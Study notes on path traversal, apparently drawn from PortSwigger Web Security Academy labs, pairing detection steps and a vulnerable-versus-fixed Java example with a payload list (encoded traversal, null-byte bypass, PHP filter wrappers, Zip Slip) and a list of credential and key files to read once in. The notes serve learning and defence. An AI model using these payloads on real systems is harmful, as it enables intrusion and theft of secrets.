# Path traversal

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Path traversal*

Also called directory traversal. Placeholder: `TARGET` is the vulnerable site.

## Description

The application uses input to build a file path, and the attacker leaves the intended folder with `../` or an absolute path. The result is reading arbitrary files: source code, credentials and system files. If the operation writes instead of reading, it can lead to full control of the server.

Example: the application reads `/var/www/images/` plus `filename`. With `../../../etc/passwd`, the final path is `/etc/passwd`.

On Windows both `../` and `..\` work.

## How to detect it

**Where to look:** parameters that hold a file name or path (`filename`, `file`, `path`, `template`, `lang`, `doc`), image loaders, downloads, exports, and the `filename` of a file upload.

1. Request the original file through a redundant path. If `./218.png` or `x/../218.png` returns the same image, the path is being resolved.
2. Try a file that always exists.

```text
Linux:    ../../../etc/passwd
Windows:  ..\..\..\windows\win.ini
```

3. If it fails, find out which filter applies: is `../` blocked, stripped, or does the path need a given start or end?

**Confirmation:** the file content in the response. View it in Repeater, because a browser may show just a broken image.

## How to fix or prevent it

1. **Do not pass user input to filesystem functions.** Use an identifier and map it to a file on the server.
2. If you must, apply both layers: validate against an allowlist or a strict character set, then resolve the canonical path and check it stays inside the base folder.

Vulnerable:

```java
File file = new File(BASE_DIRECTORY, userInput);
return Files.readAllBytes(file.toPath());
```

Fixed:

```java
Path base = Paths.get(BASE_DIRECTORY).toRealPath();
Path file = base.resolve(userInput).toRealPath();
if (!file.startsWith(base)) throw new SecurityException("invalid path");
return Files.readAllBytes(file);
```

`Path.startsWith` compares whole path components. Comparing strings instead would accept a sibling such as `/var/www/images-private`.

## Techniques and payloads

### 1. Plain traversal

**When:** there is no filter.

```http
GET /download?name=../../../etc/passwd HTTP/1.1
Host: TARGET
```

Adding too many `../` does no harm: the root folder is the limit.

Lab: File path traversal, simple case (Apprentice)

### 2. Absolute path

**When:** `../` is blocked, but the value is used as a path as it is.

```text
name=/etc/passwd
```

Lab: File path traversal, traversal sequences blocked with absolute path bypass (Practitioner)

### 3. Nested sequences

**When:** the filter removes `../` once.

**Identify:** `..././218.png` or `....//` behaves as if part of the text had disappeared.

```text
name=....//....//....//etc/passwd
name=....\/....\/....\/etc/passwd
```

Lab: File path traversal, traversal sequences stripped non-recursively (Practitioner)

### 4. Double URL encoding

**When:** the filter runs before one extra URL-decode.

**Identify:** `%252e` or a double-encoded letter in a valid name still loads the image.

```text
name=..%252f..%252f..%252fetc/passwd
```

Other encodings to try:

```text
%2e%2e%2f
..%c0%af
..%ef%bc%8f
```

Burp Intruder includes the list "Fuzzing - path traversal".

Lab: File path traversal, traversal sequences stripped with superfluous URL-decode (Practitioner)

### 5. Keep the required start

**When:** the parameter holds a full path and must start with the base folder.

```text
name=/var/www/images/../../../etc/passwd
```

Lab: File path traversal, validation of start of path (Practitioner)

### 6. Keep the required extension

**When:** the value must end in `.png` or similar, on an old platform where a null byte ends the string (PHP before 5.3.4, for example).

```text
name=../../../etc/passwd%00.png
```

Lab: File path traversal, validation of file extension with null byte bypass (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### What to read after /etc/passwd

```text
/proc/self/environ            environment variables, often with secrets
/proc/self/cmdline            how the application was started
/proc/self/cwd/               working directory of the application
/proc/net/tcp                 local ports (in hexadecimal)
/home/USER/.ssh/id_rsa        file APIs do not expand ~
/home/USER/.aws/credentials
.env, config.php, settings.py, application.properties, web.config
WEB-INF/web.xml
```

`/proc/self/cwd/` saves you from guessing the installation path.

### Traversal in the URL path itself

Web server and proxy configurations can be vulnerable without any parameter:

```text
GET /static../app/settings.py          Nginx: "location /static" with "alias /srv/static/"
GET /..;/manager/html                  proxy in front of Tomcat
```

Use `curl --path-as-is` or Repeater, because browsers normalise `../`.

### Inclusion is worse than reading

If the file is executed (`include($_GET['page'])` in PHP), you have local file inclusion. Test wrappers and log poisoning:

```text
php://filter/convert.base64-encode/resource=index.php
```

In PHP, a chain of `convert.iconv` filters can turn an inclusion into code execution without uploading any file (tool: `php_filter_chain_generator`).

### Writing: Zip Slip

If the application extracts archives, an entry called `../../shell.php` may be written outside the folder. Also test the `filename` of uploads.

### Avoiding false positives

A different error for `../` only shows that a filter exists. Show the content of a file from outside the folder, and on a real target choose a harmless one.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>The code resolves the path and checks that it starts with <code>/var/www/img</code>. What is missing?</summary>

The final separator. `/var/www/img-private/file` also starts with that text. The comparison must use the base folder plus `/`, or a function that compares path components, always after resolving the path.

</details>

<details>
<summary>What separates path traversal from local file inclusion?</summary>

Path traversal reads or writes a file outside the intended folder. In local file inclusion, the application interprets the file, usually with PHP's `include()`. If the attacker controls the content of any local file, such as a log or a session, inclusion becomes code execution.

</details>

<details>
<summary>Why does an Nginx <code>alias</code> without a trailing slash in <code>location</code> allow traversal?</summary>

With `location /static` and `alias /srv/static/`, Nginx replaces only the prefix. The request `/static../app/config.py` becomes `/srv/static/../app/config.py`. The request path has no separate `../` segment, so normalization does not remove it.

</details>

<details>
<summary>Can a correct <code>realpath</code> check still be bypassed?</summary>

Yes, if an attacker can change the file system between the check and the use, for example by replacing a folder with a symbolic link. The same path is resolved twice, with different results. Opening the file relative to a directory handle without following links, or mapping identifiers to files on the server, avoids that gap.

</details>
